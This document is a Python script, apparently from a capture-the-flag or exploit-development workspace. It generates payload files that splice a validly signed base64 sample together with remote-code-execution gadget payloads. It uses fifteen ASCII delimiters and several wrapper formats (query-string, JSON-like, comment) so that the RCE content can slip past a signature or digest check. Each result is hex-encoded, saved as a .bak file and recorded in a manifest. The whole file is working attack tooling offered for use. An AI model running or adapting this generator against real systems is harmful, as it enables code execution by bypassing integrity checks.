#!/usr/bin/env python3
"""Build inner b64+digest ASCII delimiter differential payloads."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-ascii-delimiter-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")
    valid_inner = valid_b64 + valid_digest

    separators: list[tuple[str, bytes]] = [
        ("lf", b"\n"),
        ("crlf", b"\r\n"),
        ("tab", b"\t"),
        ("space", b" "),
        ("pipe", b"|"),
        ("colon", b":"),
        ("semicolon", b";"),
        ("comma", b","),
        ("dot", b"."),
        ("amp", b"&"),
        ("question", b"?"),
        ("hash", b"#"),
        ("dashdash", b"--"),
        ("coloncolon", b"::"),
        ("pipepipe", b"||"),
    ]

    patterns = [
        ("valid_inner_sep_rce_inner", lambda rce, sep: valid_inner + sep + rce + valid_digest),
        ("rce_inner_sep_valid_inner", lambda rce, sep: rce + valid_digest + sep + valid_inner),
        ("valid_b64_sep_rce_b64_sep_digest", lambda rce, sep: valid_b64 + sep + rce + sep + valid_digest),
        ("rce_b64_sep_valid_b64_sep_digest", lambda rce, sep: rce + sep + valid_b64 + sep + valid_digest),
        ("payload_sig_payload_sig", lambda rce, sep: b"payload=" + valid_b64 + b"&sig=" + valid_digest + sep + b"payload=" + rce + b"&sig=" + valid_digest),
        ("save_digest_save_digest", lambda rce, sep: b"save=" + valid_b64 + b"&digest=" + valid_digest + sep + b"save=" + rce + b"&digest=" + valid_digest),
        ("jsonish_valid_then_rce", lambda rce, sep: b'{"save":"' + valid_b64 + b'","digest":"' + valid_digest + b'"}' + sep + b'{"save":"' + rce + b'","digest":"' + valid_digest + b'"}'),
        ("comment_valid_then_rce", lambda rce, sep: valid_inner + sep + b"#" + sep + rce + valid_digest),
    ]

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)

    generated = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for sep_name, sep in separators:
            for pattern_name, builder in patterns:
                inner = builder(rce_b64, sep)
                body = outer_hex(inner)
                label = safe(f"{len(generated):05d}_{pattern_name}_{sep_name}_{variant_name}.bak")
                dst = payload_dir / label
                dst.write_bytes(body)
                generated.append(
                    {
                        "label": label,
                        "selected_file": str(dst.relative_to(HERE)),
                        "loader_target": "rce_inner_ascii_delimiter",
                        "rce_variant": variant_name,
                        "pattern": pattern_name,
                        "separator": sep_name,
                        "separator_hex": sep.hex(),
                        "inner_len": len(inner),
                        "body_len": len(body),
                        "body_sha256": hashlib.sha256(body).hexdigest(),
                        "note": "valid signed sample and RCE b64 share one decoded inner text with ASCII delimiters/key-value wrappers",
                    }
                )

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "selected_count": len(generated),
        "selected": generated,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2), encoding="utf-8")
    lines = [
        "# inner_ascii_delimiter_payloads",
        "",
        f"sample_id: {sample['id']}",
        f"selected_count: {len(generated)}",
        "",
    ]
    for rec in generated[:120]:
        lines.append(
            f"- variant=`{rec['rce_variant']}` pattern=`{rec['pattern']}` "
            f"sep=`{rec['separator']}` file=`{rec['selected_file']}`"
        )
    (out_dir / "manifest.md").write_text("\n".join(lines) + "\n", encoding="utf-8")
    print("\n".join(lines))
    return 0 if generated else 1


if __name__ == "__main__":
    raise SystemExit(main())
